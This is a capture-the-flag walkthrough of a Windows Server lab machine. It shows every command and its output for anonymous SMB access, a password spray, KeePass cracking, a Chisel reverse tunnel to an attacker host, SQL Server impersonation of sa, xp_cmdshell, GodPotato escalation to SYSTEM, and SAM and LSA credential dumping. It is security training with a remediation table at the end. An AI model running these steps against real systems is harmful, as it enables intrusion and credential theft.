# HackSmarter – New Hire: Complete Walkthrough

## Executive Summary

**New Hire** is a standalone Windows Server 2022 machine (`WIN-0MTGMLVOBBO`) with no Active Directory. The entire chain is a **credential ladder**: every step involves a secret someone left in a document, a share, or a database permission. The "exploit" at the end is a deliberately granted SQL Server `IMPERSONATE` permission, not a memory-corruption bug.

<img width="1600" height="912" alt="48c65681-4698-4c80-8864-303c9f0abe1a" src="https://github.com/user-attachments/assets/85883f5c-7df5-485c-ae4f-27b2e0ec6988" />


**Attack path:**
1. Anonymous SMB read → HR share → onboarding email + new-hire PDF.
2. Password spray → valid low-privilege credentials.
3. IT share → KeePass database → crack master password → `fred.green` credentials.
4. WinRM access as `fred.green` → `user.txt`.
5. Local SQL Server (port 1433, firewalled) → tunnel via Chisel.
6. `IMPERSONATE` on `sa` → `EXECUTE AS LOGIN = 'sa'` → `sysadmin`.
7. Enable `xp_cmdshell` → OS command execution as the SQL service account.
8. `SeImpersonatePrivilege` → GodPotato → `NT AUTHORITY\SYSTEM` → `root.txt`.

---

## 1. Reconnaissance

A full TCP scan reveals the standard Windows footprint. The host is standalone (`WORKGROUP`), so every account is local.

```

Nmap scan report for 10.1.228.211
Host is up, received user-set (0.15s latency).
Scanned at 2026-12-10 20:08:07 +00 for 787s
Not shown: 65529 filtered tcp ports (no-response)
PORT      STATE SERVICE       REASON  VERSION
135/tcp   open  msrpc         syn-ack Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds? syn-ack
3389/tcp  open  ms-wbt-server syn-ack Microsoft Terminal Services
|_ssl-date: 2026-12-10T20:21:12+00:00; -1s from scanner time.
| rdp-ntlm-info: 
|   Target_Name: WIN-0MTGMLVOBBO
|   NetBIOS_Domain_Name: WIN-0MTGMLVOBBO
|   NetBIOS_Computer_Name: WIN-0MTGMLVOBBO
|   DNS_Domain_Name: WIN-0MTGMLVOBBO
|   DNS_Computer_Name: WIN-0MTGMLVOBBO
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-10T20:20:32+00:00
| ssl-cert: Subject: commonName=WIN-0MTGMLVOBBO
| Issuer: commonName=WIN-0MTGMLVOBBO
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-08-29T19:25:58
| Not valid after:  2027-02-28T19:25:58
| MD5:   c39e:d38e:37eb:4466:089b:4795:fc90:dabc
| SHA-1: f207:146c:2797:cc64:6189:fc58:07ff:3823:bea7:06db
| -----BEGIN CERTIFICATE-----
| MIIC4jCCAcqgAwIBAgIQM2WaS7IG0JRNzqygLJly1zANBgkqhkiG9w0BAQsFADAa
| MRgwFgYDVQQDEw9XSU4tME1UR01MVk9CQk8wHhcNMjYwODI5MTkyNTU4WhcNMjcw
| MjI4MTkyNTU4WjAaMRgwFgYDVQQDEw9XSU4tME1UR01MVk9CQk8wggEiMA0GCSqG
| SIb3DQEBAQUAA4IBDwAwggEKAoIBAQDHvX2Pg0upmN5uiRYQyHfuTPPWPxt6yK2d
| f2Z+ClYMm/vZ+rgKrLOcfFl5L6hRZmhULfo/haWGZZ9mFdQCdLfEOW9S6lQ+hODu
| VOkDVXYclVF8SJQzQybrRocWDb8CTI1oJOMSo5870XItvaAKSCHtbFnOWBI9nivr
| wSDrcFFu/DR97QbUPBdjQp84CWmV7cmCX5dTubvFxRN2fur4gE0zH37qEgOlYtTU
| czLhtFesvsRa5mJsVeXT8yUf/uA98iKNH1geFo9GxBXUVxuHH9br/aJmkk0K1dcP
| M9EVU3SUQoF7p/TnbBV/DyFERycjK9vOKbWLV2C2w/DNunYsqYGtAgMBAAGjJDAi
| MBMGA1UdJQQMMAoGCCsGAQUFBwMBMAsGA1UdDwQEAwIEMDANBgkqhkiG9w0BAQsF
| AAOCAQEAQAlzR737ucY37+9owMbk/CBCyre6OcW/3vKL8O8vQccr2I5ONZqr9grJ
| tDU45PxkztLJ4Qpc/T8Kxu6isono5gPVIJo8g1rGmwQ+RBTeVEejoPcBMxoff9Yl
| B3zOOVRXp9Tz4aiBAVNor6Rv07KAzb51TbYu+XZxlue/meBv2ZBP3q/HbQYMu9Ou
| gC26QHQrOfy/u2NenqQr2EtPLASqVlKmiIQTUvSKpXzn6GampLCFO+mmDRWITj6m
| YDa3c90zDNw5lLhClnyFf4eRcXNfjxI/hkyZ0Kl8xwxtix9RGXU+1dGLFYVxmv29
| T/5fe5K1nkZ+XQynyDEsUe2X+UH33g==
|_-----END CERTIFICATE-----
5985/tcp  open  http          syn-ack Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
49670/tcp open  msrpc         syn-ack Microsoft Windows RPC
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-12-10T20:20:36
|_  start_date: N/A
| p2p-conficker: 
|   Checking for Conficker.C or higher...
|   Check 1 (port 61751/tcp): CLEAN (Timeout)
|   Check 2 (port 10984/tcp): CLEAN (Timeout)
|   Check 3 (port 64528/udp): CLEAN (Timeout)
|   Check 4 (port 65268/udp): CLEAN (Timeout)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
|_clock-skew: mean: -1s, deviation: 0s, median: -2s
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled but not required

Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Thu Dec 10 20:21:14 2026 -- 1 IP address (1 host up) scanned in 787.22 seconds

```

**Key findings:**
- `135/tcp` – MSRPC (Endpoint Mapper)
- `139/445/tcp` – SMB
- `3389/tcp` – RDP
- `5985/tcp` – WinRM
- `49668/tcp` – Dynamic RPC (Print Spooler, **not part of the intended path**)

SMB signing is enabled but not required, which is worth noting for relay attacks if a hash is captured later. Port 1433 does **not** appear externally — the SQL Server is firewalled and only reachable from the host itself.

---

## 2. Initial Access: Anonymous SMB → Credentials

### 2.1 Anonymous Share Enumeration

A null session lists custom shares that should not be world-readable.

```
smbclient -L //10.1.228.211 -N
```

The **HR** share is accessible without credentials. Inside, two files form the foothold:
- An onboarding email stating a temporary password issued to all new starters.
- A PDF listing the new-hire names (e.g., `lynda.smith`, `fred.green`, `tim.torner`).

### 2.2 Password Spray

Using the temporary password from the email against the names from the PDF, spray SMB.

```
┌─[10.200.138.252]─[donmed@MyBitByte]─[~/LAB/Hacksmarter/NewHire]
└──╼ [★ ]$ nxc smb 10.1.228.211 -u users.txt -p 'MegaCorp2026!' --shares
SMB         10.1.228.211    445    WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (signing:False) (SMBv1:False)
SMB         10.1.228.211    445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\tim.torner:MegaCorp2026! 
SMB         10.1.228.211    445    WIN-0MTGMLVOBBO  [*] Enumerated shares
SMB         10.1.228.211    445    WIN-0MTGMLVOBBO  Share           Permissions     Type       Remark
SMB         10.1.228.211    445    WIN-0MTGMLVOBBO  -----           -----------     ----       ------
SMB         10.1.228.211    445    WIN-0MTGMLVOBBO  ADMIN$                          DISKTREE   Remote Admin
SMB         10.1.228.211    445    WIN-0MTGMLVOBBO  C$                              DISKTREE   Default share
SMB         10.1.228.211    445    WIN-0MTGMLVOBBO  HR              READ            DISKTREE   
SMB         10.1.228.211    445    WIN-0MTGMLVOBBO  IPC$            READ            IPC        Remote IPC
SMB         10.1.228.211    445    WIN-0MTGMLVOBBO  IT              READ            DISKTREE
```

Two accounts authenticate successfully: the new hires who have not yet changed their password. Ignore any `(Guest)` results — those are failed logins falling back to the Guest account.

### 2.3 IT Share → KeePass → `fred.green`

One working account (e.g., `tim.torner`) has **read access to the IT share**.

```
smbclient //10.1.228.211/IT -U 'tim.torner%MegaCorp2026!'
```

Download the KeePass 1 database (`.kdb`). Crack the master password:

```
keepass2john database.kdb > keepass.hash
john keepass.hash --wordlist=/usr/share/wordlists/rockyou.txt
```

The master password is `princess` (line 6 of rockyou.txt). Open the vault in KeePassXC; it contains the password for **`fred.green`**.

<img width="811" height="350" alt="image" src="https://github.com/user-attachments/assets/c6a6053f-be5b-492e-ae34-428b3c5ba3b4" />



---

## 3. Foothold: WinRM as `fred.green`

```
evil-winrm -i 10.1.228.211 -u fred.green -p '<password_from_kdb>'
```

Retrieve `user.txt` from `C:\Users\fred.green\Desktop\`.

At this point you have a low-privilege shell. The intended pivot is **local SQL Server**.

---

## 4. Pivoting to SQL Server

Port 1433 is listening on localhost but firewalled from outside. Use **Chisel** to tunnel it back through the WinRM session.

**On attacker:**
```
chisel server -p 8080 --reverse
```

**On target (via WinRM):**
```cmd
.\chisel.exe client <ATTACKER_IP>:8080 R:1433:127.0.0.1:1433
```

Now `127.0.0.1:1433` on your machine reaches the SQL instance.

Connect with Impacket's `mssqlclient.py` using Windows Authentication:

```
impacket-mssqlclient 'fred.green:<password>@127.0.0.1' -windows-auth
```

The instance is **SQL Server 2025 Express**, Windows-Auth-only (`windows_auth_only = 1`). `fred.green` maps to `guest` in `master` and holds **none** of the fixed server roles (`sysadmin`, `securityadmin`, `serveradmin`, `dbcreator` are all `0`).

---

## 5. Privilege Escalation: `IMPERSONATE` → `sysadmin`

Despite being a `guest`, `fred.green` has a critical misconfiguration: **`IMPERSONATE` on the `sa` login**.

### 5.1 Confirm the Grant

```
SELECT grantee.name AS grantee, grantor.name AS grantor, perm.permission_name
FROM sys.server_permissions perm
JOIN sys.server_principals grantee ON perm.grantee_principal_id = grantee.principal_id
JOIN sys.server_principals grantor ON perm.grantor_principal_id = grantor.principal_id
WHERE perm.permission_name = 'IMPERSONATE';
```

Output:

```
grantee                     grantor   permission_name
WIN-0MTGMLVOBBO\fred.green  sa        IMPERSONATE
```

### 5.2 Impersonate `sa`

```
EXECUTE AS LOGIN = 'sa';
SELECT SUSER_SNAME() AS now_user, IS_SRVROLEMEMBER('sysadmin') AS is_sysadmin;
REVERT;
```

Result: `now_user = sa`, `is_sysadmin = 1`. **You now have full `sysadmin` control**.

### 5.3 Make It Permanent (Optional)

```
EXECUTE AS LOGIN = 'sa';
ALTER SERVER ROLE sysadmin ADD MEMBER [WIN-0MTGMLVOBBO\fred.green];
REVERT;
```

Verify without impersonation:
```
SELECT SUSER_SNAME(), IS_SRVROLEMEMBER('sysadmin');
```

Expected: `WIN-0MTGMLVOBBO\fred.green`, `1`.

---

## 6. `xp_cmdshell` → OS Command Execution

`xp_cmdshell` is disabled by default (`value_in_use = 0`). Now that you are `sysadmin`, enable it.

```
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
```

Confirm execution and identify the service account:

```
SELECT name, value_in_use FROM sys.configurations WHERE name = 'xp_cmdshell';
EXEC xp_cmdshell 'whoami /all';
```

The output shows the SQL service account running with **`SeImpersonatePrivilege` enabled** — the classic Potato-family escalation primitive.

---

## 7. SYSTEM via `SeImpersonatePrivilege`

Upload **GodPotato** (or **PrintSpoofer**) to the target and execute it through `xp_cmdshell` to spawn a SYSTEM process.

```cmd
sqlcmd -S WIN-0MTGMLVOBBO\SQLEXPRESS -E -C -Q "EXEC xp_cmdshell 'C:\Windows\Temp\GodPotato.exe -cmd \"cmd /c whoami /all\"';"
```

Expected: `nt authority\system` with full privileges.

From here you can:

- Change the password of  `Administrator`  via GodPotato:
  
  ```
  sqlcmd -S WIN-0MTGMLVOBBO\SQLEXPRESS -E -C -Q "EXEC xp_cmdshell 'C:\Windows\Temp\GodPotato.exe -cmd \"cmd /c net user Administrator Password123@"';"
  ```

- Dump SAM using NXC for offline credential extraction:
  
```
┌─[10.200.138.252]─[donmed@MyBitByte]─[~/LAB/Hacksmarter/NewHire/IT]
└──╼ [★ ]$ nxc smb 10.1.228.211 -u administrator -p 'Password123@' --sam
SMB         10.1.228.211    445    WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (signing:False) (SMBv1:False)
SMB         10.1.228.211    445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\administrator:Password123@ (Pwn3d!)
SMB         10.1.228.211    445    WIN-0MTGMLVOBBO  [*] Dumping SAM hashes
SMB         10.1.228.211    445    WIN-0MTGMLVOBBO  Administrator:500:aad3b435b51404eeaad3b435b51404ee:cc8147f790c91200a3e02c2ebc65f9fb:::
```

- Dump LSA using NXC to look for sysadmin Password:
  
```
┌─[10.200.138.252]─[donmed@MyBitByte]─[~/LAB/Hacksmarter/NewHire/IT]
└──╼ [★ ]$ nxc smb 10.1.228.211 -u administrator -p 'Password123@' --lsa
SMB         10.1.228.211    445    WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (signing:False) (SMBv1:False)
SMB         10.1.228.211    445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\administrator:Password123@ (Pwn3d!)
SMB         10.1.228.211    445    WIN-0MTGMLVOBBO  [*] Dumping LSA secrets
SMB         10.1.228.211    445    WIN-0MTGMLVOBBO  dpapi_machinekey:e264db1da579692a927912f93b925ee14ebcda68
SMB         10.1.228.211    445    WIN-0MTGMLVOBBO  dpapi_userkey:ee843cb11d8a754f2679494e51641366252d6551
SMB         10.1.228.211    445    WIN-0MTGMLVOBBO  sysadmin:<Password>

```
- Submit the FLAG:
  
<img width="998" height="171" alt="image" src="https://github.com/user-attachments/assets/281b0734-2e4e-4b80-9993-567fbf7b7873" />


---

## Key Findings for the Report

| Finding | Severity | Remediation |
| :--- | :--- | :--- |
| Anonymous SMB read on HR share | High | Require authentication for all shares; remove `Everyone` / `ANONYMOUS LOGON` permissions. |
| Weak temporary password sprayed across accounts | High | Enforce unique, strong initial passwords; force change at first logon. |
| KeePass database with weak master password on IT share | High | Never store credential vaults on network shares; use strong master passwords + key files. |
| Excessive `IMPERSONATE` grant on `sa` | **Critical** | `REVOKE IMPERSONATE ON LOGIN::[sa] FROM [WIN-0MTGMLVOBBO\fred.green];` Audit all `IMPERSONATE` grants (`sys.server_permissions WHERE permission_name='IMPERSONATE'`). |
| `xp_cmdshell` enabled via sysadmin | High | Disable `xp_cmdshell`; restrict `sysadmin` to dedicated service accounts; monitor `sp_configure` changes. |
| `SeImpersonatePrivilege` on SQL service account | High | Inherent to service accounts — the real fix is preventing the `IMPERSONATE` escalation that exposes it. Use managed service accounts and least privilege. |

---
